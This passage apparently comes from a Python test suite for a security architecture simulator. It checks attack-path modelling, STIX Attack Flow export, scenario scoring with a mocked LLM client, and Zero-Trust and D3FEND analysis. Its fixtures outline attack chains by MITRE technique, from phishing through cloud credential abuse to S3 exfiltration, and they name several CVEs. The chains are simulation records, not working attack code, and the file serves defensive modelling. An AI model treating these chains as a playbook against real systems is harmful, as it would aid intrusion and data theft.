    opt = tree["optimal_cut_set"]
    assert opt["components"]
    assert opt["coverage_pct"] == 100
    wi = simulate_attack_defense_what_if(tree, opt["components"])
    assert wi["risk_reduction_pct"] == 100

    # Check corp_email Blast Radius directly on a full graph including corp_email
    blast_rows, _, _ = _compute_blast_radius_and_depth(ent)
    # Build extended check via helper on a minimal email->workstation->db topology
    mini = ArchitectureSpec(
        name="MiniEmail",
        components=[
            InfraComponent(id="email_gw", name="Email", type=AssetType.EMAIL_GATEWAY, zone=NetworkZone.INTERNET, exposure="public"),
            InfraComponent(id="ws", name="WS", type=AssetType.WORKSTATION, zone=NetworkZone.CORPORATE, exposure="internal"),
            InfraComponent(id="db", name="DB", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="restricted", criticality="tier0_crown_jewel"),
        ],
        edges=[
            InfraEdge(source="ws", target="email_gw", protocol="https", allowed_ports=[443]),
            InfraEdge(source="ws", target="db", protocol="tcp/5432", allowed_ports=[5432]),
        ],
    )
    mini_blast, _, _ = _compute_blast_radius_and_depth(mini)
    email_row = next(r for r in mini_blast if r["component_id"] == "email_gw")
    assert email_row["reachable_assets"] >= 1
    assert blast_rows  # enterprise non-empty

    # 4. STIX 2.1 / MITRE Attack Flow v2 fields & extension-definition
    fw = analyze_scenario_threat_frameworks(imds_blocked_then_irsa, ent)
    bundle = fw["attack_flow_v2"]
    objs = bundle["objects"]
    assert objs[0]["type"] == "attack-flow"
    assert objs[-1]["type"] == "extension-definition"
    af_ext_id = objs[-1]["id"]
    ext_creator = objs[-1]["created_by_ref"]
    assert any(o["type"] == "identity" and o["id"] == ext_creator for o in objs)
    for o in objs[:-1]:
        if o["type"] == "identity":
            assert o["created"].endswith("Z")
            assert o["modified"].endswith("Z")
            continue
        assert o["created"].endswith("Z")
        assert o["modified"].endswith("Z")
        assert af_ext_id in o["extensions"]
        if o["type"] == "attack-action":
            assert str(o["tactic_id"]).startswith("TA")

    # 5. Refine 2nd Judge call receives verifier_warnings
    judge_payloads: list[dict] = []

    class _ParityClient(OpenAICompatibleLLMClient):
        def __init__(self) -> None:
            self.cfg = LLMConfig(base_url="http://localhost:0/v1", api_key="test", model="mock")

        def complete_json(self, system_prompt: str, user_prompt: str) -> dict:
            step = {
                "source_component": "external",
                "target_component": "edge_waf",
                "movement_type": "initial_access",
                "movement_vector": "HTTPS/443",
                "log_source": "waf",
                "mitre_tactic": "Initial Access",
                "mitre_technique": "T1190",
                "event_type": "waf_probe",
                "action": "block",
                "outcome": "blocked",
                "severity": "high",
                "details": {"uri_path": "/a", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
            }
            if "ADDITIONAL distinct" in system_prompt:
                return {"candidates": [{"id": "par_b", "name": "B", "actor_category": "external_attacker", "steps": [step]}]}
            if "Purple-Team" in system_prompt:
                judge_payloads.append(json.loads(user_prompt))
                return {"judgments": []}
            if "rubric_weaknesses" in user_prompt:
                return {"id": "par_a_refined", "name": "A2", "actor_category": "external_attacker", "steps": [step]}
            return {"id": "par_a", "name": "A", "actor_category": "external_attacker", "steps": [step]}

    generate_scenarios_best_of_n(
        "WAF probe",
        ent,
        num_candidates=2,
        quality_mode="deep",
        llm_client=_ParityClient(),
        use_llm=True,
    )
    assert len(judge_payloads) >= 2
    for jp in judge_payloads:
        for cand in jp["candidates"]:
            assert "verifier_warnings" in cand


def test_raw_vs_healed_triage_scoring() -> None:
    from archsim.models import LogSourceType
    from archsim.security.scoring import score_scenario_candidate
    from archsim.security.verifier import verify_custom_scenario
    from archsim.simulator.dsl import CustomAttackScenario, CustomScenarioStep, _infer_missing_movement_fields

    ent = _load_enterprise()
    raw_steps = [
        CustomScenarioStep(
            source_component=None,
            target_component="edge_waf",
            log_source=LogSourceType.WAF,
            mitre_tactic="Initial Access",
            mitre_technique="T1190",
            event_type="waf_probe",
            action="block",
            outcome="blocked",
            severity="high",
            burst_count=5,
            details={"uri_path": "/api", "http_method": "GET"},  # omitted src_ip & session_id
        ),
    ]
    healed_steps = _infer_missing_movement_fields(raw_steps, ent)
    sc = CustomAttackScenario(
        id="raw_vs_healed",
        name="Raw vs healed triage check",
        description="Checks raw LLM vs auto-healed Axis 4 credit.",
        actor_category="external_attacker",
        steps=healed_steps,
    )
    rep = verify_custom_scenario(sc, ent)
    score_as_raw = score_scenario_candidate(sc, ent, rep, prompt="waf", raw_steps=healed_steps)
    score_with_raw = score_scenario_candidate(sc, ent, rep, prompt="waf", raw_steps=raw_steps)

    t_as_raw = next(m for m in score_as_raw.metrics if m.key == "triage_and_correlation")
    t_with_raw = next(m for m in score_with_raw.metrics if m.key == "triage_and_correlation")
    assert t_as_raw.points > t_with_raw.points
    assert "auto-filled" in t_with_raw.explanation
    assert "auto-filled" not in t_as_raw.explanation


def test_internal_src_ip_preserved_across_public_idp_saas_hop() -> None:
    from archsim.models import ActorCategory, LogSourceType
    from archsim.simulator.dsl import CustomScenarioStep, _infer_missing_movement_fields

    ent = _load_enterprise()

    # 1. Phishing -> corporate_workstations -> public corp_okta -> aws_iam -> prod_s3 preserves workstation IP
    steps_phish = [
        CustomScenarioStep(
            source_component="external",
            target_component="corp_email",
            log_source=LogSourceType.EMAIL_SECURITY,
            mitre_tactic="Initial Access",
            mitre_technique="T1566.001",
            event_type="phish_deliver",
            action="deliver",
            outcome="alert",
            details={"src_ip": "{client_ip}"},
        ),
        CustomScenarioStep(
            source_component="corp_email",
            target_component="corporate_workstations",
            log_source=LogSourceType.EDR_NETWORK,
            mitre_tactic="Execution",
            mitre_technique="T1059",
            event_type="ws_exec",
            action="exec",
            outcome="alert",
            details={"src_ip": "10.10.14.87"},
        ),
        CustomScenarioStep(
            source_component="corporate_workstations",
            target_component="corp_okta",
            log_source=LogSourceType.IDP_AUTH,
            mitre_tactic="Credential Access",
            mitre_technique="T1621",
            event_type="okta_mfa_push",
            action="mfa_approve",
            outcome="success",
            details={"src_ip": "{client_ip}"},
        ),
        CustomScenarioStep(
            source_component="corp_okta",
            target_component="aws_iam",
            log_source=LogSourceType.IAM_AUDIT,
            mitre_tactic="Lateral Movement",
            mitre_technique="T1078.004",
            event_type="saml_assume",
            action="sts:AssumeRoleWithSAML",
            outcome="success",
            details={"src_ip": "{client_ip}"},
        ),
        CustomScenarioStep(
            source_component="aws_iam",
            target_component="prod_s3",
            log_source=LogSourceType.STORAGE_ACCESS,
            mitre_tactic="Exfiltration",
            mitre_technique="T1530",
            event_type="s3_exfil",
            action="s3:GetObject",
            outcome="success",
            details={"src_ip": "{client_ip}"},
        ),
    ]
    norm = _infer_missing_movement_fields(steps_phish, ent, actor_category=ActorCategory.EXTERNAL_ATTACKER)
    assert norm[0].details["src_ip"] == "{client_ip}"
    assert norm[1].details["src_ip"] == "10.10.14.87"
    assert norm[2].details["src_ip"] == "10.10.14.87"
    assert norm[3].details["src_ip"] == "10.10.14.87"
    assert norm[4].details["src_ip"] == "10.10.14.87"

    # 2. Direct external -> corp_okta -> aws_iam (NO prior internal workstation) keeps {client_ip}
    steps_ext = [
        CustomScenarioStep(
            source_component="external",
            target_component="corp_okta",
            log_source=LogSourceType.IDP_AUTH,
            mitre_tactic="Initial Access",
            mitre_technique="T1078",
            event_type="okta_login",
            action="login",
            outcome="success",
            details={"src_ip": "{client_ip}"},
        ),
        CustomScenarioStep(
            source_component="corp_okta",
            target_component="aws_iam",
            log_source=LogSourceType.IAM_AUDIT,
            mitre_tactic="Lateral Movement",
            mitre_technique="T1078.004",
            event_type="saml_assume",
            action="sts:AssumeRoleWithSAML",
            outcome="success",
            details={"src_ip": "{client_ip}"},
        ),
    ]
    norm_ext = _infer_missing_movement_fields(steps_ext, ent, actor_category=ActorCategory.EXTERNAL_ATTACKER)
    assert norm_ext[0].details["src_ip"] == "{client_ip}"
    assert norm_ext[1].details["src_ip"] == "{client_ip}"


def test_new_blueprints_and_nl_identity_trust_inference() -> None:
    from archsim.parsers.natural_language import (
        TOPOLOGY_BLUEPRINTS,
        _parse_natural_language_rules,
        apply_cloud_and_solutions_overrides,
        apply_topology_generation_options,
    )
    from archsim.security.threat_model import analyze_topology_threat_model
    from archsim.security.verifier import verify_topology

    for bp_key in ("healthcare_emr_hybrid", "ecommerce_high_traffic"):
        assert bp_key in TOPOLOGY_BLUEPRINTS
        base = _parse_natural_language_rules(bp_key)
        spec = apply_topology_generation_options(base, blueprint=bp_key, security_posture="realistic")
        rep = verify_topology(spec)
        assert rep.passed is True, rep.errors
        tm = analyze_topology_threat_model(spec)
        assert tm["unmediated_crossings_count"] == 0

    # Cloud & solution overrides apply cleanly on top of blueprint
    ecom_base = apply_topology_generation_options(
        _parse_natural_language_rules("ecommerce"),
        blueprint="ecommerce_high_traffic",
    )
    ecom_gcp = apply_cloud_and_solutions_overrides(ecom_base, cloud_env="gcp", solutions="CrowdStrike, Wazuh")
    by_type = {c.type.value: c for c in ecom_gcp.components}
    assert by_type["kubernetes"].vendor == "gcp_gke"
    assert by_type["database"].vendor == "gcp_cloudsql"
    assert by_type["object_storage"].vendor == "gcp_gcs"

    # Rule-mode NL parser infers identity_trust edges, crown jewels, and explicit CVEs/SSH misconfig
    nl_spec = _parse_natural_language_rules(
        "AWS EKS cluster with WAF, ALB, PostgreSQL RDS, S3, Okta SSO, IAM, Bastion with SSH password auth, "
        "Active Directory, CrowdStrike EDR, Wazuh SIEM, CVE-2024-21626"
    )
    assert any(e.edge_type == "identity_trust" for e in nl_spec.edges)
    assert any(c.criticality == "tier0_crown_jewel" for c in nl_spec.components if c.type.value == "database")
    assert any("CVE-2024-21626" in c.vulnerabilities for c in nl_spec.components)
    assert any("ssh_password_auth" in c.vulnerabilities for c in nl_spec.components if c.type.value == "bastion")


def test_attack_path_asset_specific_ttps_and_selectable_candidates() -> None:
    from fastapi.testclient import TestClient

    from archsim.parsers.natural_language import _parse_natural_language_rules, apply_topology_generation_options
    from archsim.security.verifier import verify_custom_scenario
    from archsim.simulator.dsl import build_attack_path_scenario

    spec = apply_topology_generation_options(
        _parse_natural_language_rules("saas"),
        blueprint="aws_eks_saas",
        security_posture="vulnerable_lab",
    )
    hops = ["edge_waf", "public_alb", "prod_eks", "aws_iam", "prod_s3"]
    sc = build_attack_path_scenario(hops, spec)
    assert len(sc.steps) == 5
    by_dst = {s.target_component: s for s in sc.steps}
    assert by_dst["edge_waf"].mitre_technique == "T1190"
    assert by_dst["prod_eks"].mitre_technique == "T1609"
    assert by_dst["aws_iam"].mitre_technique == "T1098.001"
    assert by_dst["prod_s3"].mitre_technique == "T1530"
    assert all(s.produces_facts for s in sc.steps)
    assert all(s.requires_facts for s in sc.steps[1:])
    rep = verify_custom_scenario(sc, spec)
    assert rep.passed is True, rep.errors

    # Best-of-N compile endpoint includes selectable yaml/steps/verification on every candidate
    import importlib

    app_mod = importlib.import_module("archsim.api.app")
    client = TestClient(app_mod.app)
    resp = client.post(
        "/api/v1/scenarios/compile",
        json={
            "prompt": "External attack through WAF into EKS IAM and S3 exfiltration",
            "architecture": spec.model_dump(mode="json"),
            "num_candidates": 3,
            "quality_mode": "deep",
            "use_llm": False,
        },
    )
    assert resp.status_code == 200, resp.text
    cands = resp.json()["candidates"]
    assert len(cands) >= 2
    for cand in cands:
        assert "yaml" in cand and "scenarios:" in cand["yaml"]
        assert isinstance(cand.get("steps"), list) and len(cand["steps"]) >= 1
        assert isinstance(cand.get("verification"), dict) and "passed" in cand["verification"]


def test_bundle_ab_threat_model_and_graph_paths() -> None:
    from archsim.models import LogSourceType
    from archsim.security.threat_model import analyze_topology_threat_model, map_technique_to_d3fend
    from archsim.simulator.context import TopologyContext
    from archsim.simulator.threats.graph_path import find_attack_paths

    # 1. SIEM-only topology must not receive Zero-Trust PDP credit
    siem_only = ArchitectureSpec(
        name="SiemOnly",
        components=[
            InfraComponent(id="waf", name="WAF", type=AssetType.WAF, zone=NetworkZone.DMZ, exposure="public"),
            InfraComponent(id="app", name="App", type=AssetType.WEB_APP, zone=NetworkZone.PRIVATE_APP, exposure="internal"),
            InfraComponent(id="siem", name="SIEM", type=AssetType.SIEM, zone=NetworkZone.MANAGEMENT, exposure="restricted"),
        ],
        edges=[
            InfraEdge(source="waf", target="app", protocol="https", allowed_ports=[443]),
            InfraEdge(source="app", target="siem", protocol="https", allowed_ports=[1514]),
        ],
    )
    tm_siem_only = analyze_topology_threat_model(siem_only)
    assert tm_siem_only["stride"]["S"]["covered"] is False
    # 25 (PEP) + 0 (no PDP credit for SIEM!) + 20 (SIEM fed) + 15 (no exposed DS) + 15 (no unmediated) = 75
    assert tm_siem_only["zero_trust_score"] == 75

    # 2. Downward egress DATA -> INTERNET without PEP is unmediated
    egress_spec = ArchitectureSpec(
        name="EgressLeak",
        components=[
            InfraComponent(id="db", name="DB", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="restricted"),
            InfraComponent(id="ext_mail", name="Ext", type=AssetType.EMAIL_GATEWAY, zone=NetworkZone.INTERNET, exposure="public"),
        ],
        edges=[InfraEdge(source="db", target="ext_mail", protocol="https", allowed_ports=[443])],
    )
    tm_egress = analyze_topology_threat_model(egress_spec)
    assert tm_egress["unmediated_crossings_count"] >= 1

    # 3. Posture gaps deduct Zero-Trust score
    clean = ArchitectureSpec(
        name="CleanZT",
        components=[
            InfraComponent(id="waf", name="WAF", type=AssetType.WAF, zone=NetworkZone.DMZ, exposure="public"),
            InfraComponent(id="app", name="App", type=AssetType.WEB_APP, zone=NetworkZone.PRIVATE_APP, exposure="internal"),
            InfraComponent(id="db", name="DB", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="restricted"),
            InfraComponent(id="iam", name="IAM", type=AssetType.IAM, zone=NetworkZone.CLOUD_CONTROL_PLANE, exposure="restricted"),
            InfraComponent(id="siem", name="SIEM", type=AssetType.SIEM, zone=NetworkZone.MANAGEMENT, exposure="restricted"),
        ],
        edges=[
            InfraEdge(source="waf", target="app", protocol="https", allowed_ports=[443]),
            InfraEdge(source="app", target="db", protocol="tcp/5432", allowed_ports=[5432]),
            InfraEdge(source="app", target="iam", protocol="oidc", edge_type="identity_trust", allowed_ports=[443]),
            InfraEdge(source="app", target="siem", protocol="https", allowed_ports=[1514]),
        ],
    )
    dirty = clean.model_copy(deep=True)
    dirty.components[1].vulnerabilities = ["imds_v1", "CVE-2021-44228"]
    dirty.components[2].vulnerabilities = ["public_bucket"]
    assert analyze_topology_threat_model(dirty)["zero_trust_score"] < analyze_topology_threat_model(clean)["zero_trust_score"]

    # 4. Expanded D3FEND mappings
    assert any(x["id"] == "D3-CS" for x in map_technique_to_d3fend("T1552.005"))
    assert any(x["id"] == "D3-CI" for x in map_technique_to_d3fend("T1611"))
    assert any(x["id"] == "D3-CH" for x in map_technique_to_d3fend("T1003.001"))

    # 5. find_attack_paths traverses unlogged intermediate node & multiple paths via shared choke
    choke_spec = ArchitectureSpec(
        name="ChokePaths",
        components=[
            InfraComponent(id="waf", name="WAF", type=AssetType.WAF, zone=NetworkZone.DMZ, exposure="public", log_sources=[LogSourceType.WAF]),
            InfraComponent(id="proxy_unlogged", name="Proxy", type=AssetType.LOAD_BALANCER, zone=NetworkZone.DMZ, exposure="internal", log_sources=[]),
            InfraComponent(id="choke", name="EKS", type=AssetType.KUBERNETES, zone=NetworkZone.PRIVATE_APP, exposure="internal", log_sources=[LogSourceType.K8S_AUDIT]),
            InfraComponent(id="db1", name="DB1", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="restricted", log_sources=[LogSourceType.DB_AUDIT]),
            InfraComponent(id="s3", name="S3", type=AssetType.OBJECT_STORAGE, zone=NetworkZone.DATA, exposure="restricted", log_sources=[LogSourceType.STORAGE_ACCESS]),
        ],
        edges=[
            InfraEdge(source="waf", target="proxy_unlogged", protocol="https", allowed_ports=[443]),
            InfraEdge(source="proxy_unlogged", target="choke", protocol="https", allowed_ports=[443]),
            InfraEdge(source="choke", target="db1", protocol="tcp/5432", allowed_ports=[5432]),
            InfraEdge(source="choke", target="s3", protocol="https", allowed_ports=[443]),
        ],
    )
    choke_paths = find_attack_paths(TopologyContext(choke_spec), max_hops=5)
    goals = {p[-1][0].id for p in choke_paths}
    assert {"db1", "s3"} <= goals
